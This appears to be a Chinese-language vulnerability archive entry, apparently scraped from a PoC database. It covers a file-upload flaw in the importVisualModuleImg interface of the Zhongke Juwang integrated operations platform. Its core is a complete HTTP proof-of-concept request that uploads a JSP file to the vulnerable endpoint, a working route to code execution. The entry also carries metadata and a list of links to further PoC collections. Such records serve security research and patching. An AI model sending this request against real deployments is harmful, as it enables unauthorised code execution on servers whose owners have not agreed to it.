---
title: 北京中科聚网一体化运营平台importVisualModuleImg接口文件上传漏洞
cve: ''
severity: 中危
type: Code-execution
vendor: ''
product: 中科聚网一体化运营平台
published: '2024-07-27'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=753510
biupoc_url: https://poc.biu.life/ti/v165B5K0sui8G2pEAHs7gZnPBYtRC8JpLFIxwSY73tT_RcrDRAp2K1HpgIa5EMWO-gCvJbNnQ8aJCPccRInMEWYD3As5s8ryepsJgF06vVn0Ps1D0nPTnpWVszTmXcHb4Ay4ZXhPw7oYC4XwFisw
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://zhuanlan.zhihu.com/p/4249525215
- https://github.com/zeroChen00/exp-poc
- https://www.6cloudtech.com/portal/article/index/id/1325.html
---

# 北京中科聚网一体化运营平台importVisualModuleImg接口文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v165B5K0sui8G2pEAHs7gZnPBYtRC8JpLFIxwSY73tT_RcrDRAp2K1HpgIa5EMWO-gCvJbNnQ8aJCPccRInMEWYD3As5s8ryepsJgF06vVn0Ps1D0nPTnpWVszTmXcHb4Ay4ZXhPw7oYC4XwFisw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Code-execution
- **影响产品**：中科聚网一体化运营平台
- **收录日期**：2024-07-27
- **PoC 状态**：Public

## 描述

北京中科聚网一体化运营平台存在文件上传漏洞。此漏洞是由于importVisualModuleImg接口对用户上传的文件缺乏校验导致的。

## PoC

```http
POST /manage/tplresource/importVisualModuleImg?moduleId=2 HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: en
Connection: keep-alive
Content-Length: 198
Content-Type: multipart/form-data; boundary=----9979a3f1-cdb1-43af-af88-a9b48b67cf71
Cookie: JSESSIONID=9438c497-92ad-4800-b821-20602adec4ac; rememberMe=dcOzuzCzFrtr02GhN9IwcsR9v759kvzO9wq/upEQ0jwsU5y/25kFW52CaKmZoRP7pwH979ifBBXB3b+li3PSXwZmxnh+bMgi6kv5vv8WNkNdy1pblj7sPxtwIm71auJPyyOl+aMKAhk/71leMQLpneRk/8f6USYL/acFuWhpjyuVU6oP6YJdIoCKGgdxAiUk;
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36

------9979a3f1-cdb1-43af-af88-a9b48b67cf71
Content-Disposition: form-data; name="file"; filename="tmp.jsp"
Content-Type: multipart/form-data

6666
------9979a3f1-cdb1-43af-af88-a9b48b67cf71--
```

独立文件：[`pocs/2024/2024_北京中科聚网一体化运营平台importvisualmoduleimg接口文件上传漏洞.http`](../../pocs/2024/2024_北京中科聚网一体化运营平台importvisualmoduleimg接口文件上传漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=753510
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91/%E5%8C%97%E4%BA%AC%E4%B8%AD%E7%A7%91%E8%81%9A%E7%BD%91%E4%B8%80%E4%BD%93%E5%8C%96%E8%BF%90%E8%90%A5%E5%B9%B3%E5%8F%B0importVisualModuleImg%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1814248277961515009
- https://cn-sec.com/archives/2925137.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://zhuanlan.zhihu.com/p/4249525215
- https://github.com/zeroChen00/exp-poc
- https://www.6cloudtech.com/portal/article/index/id/1325.html
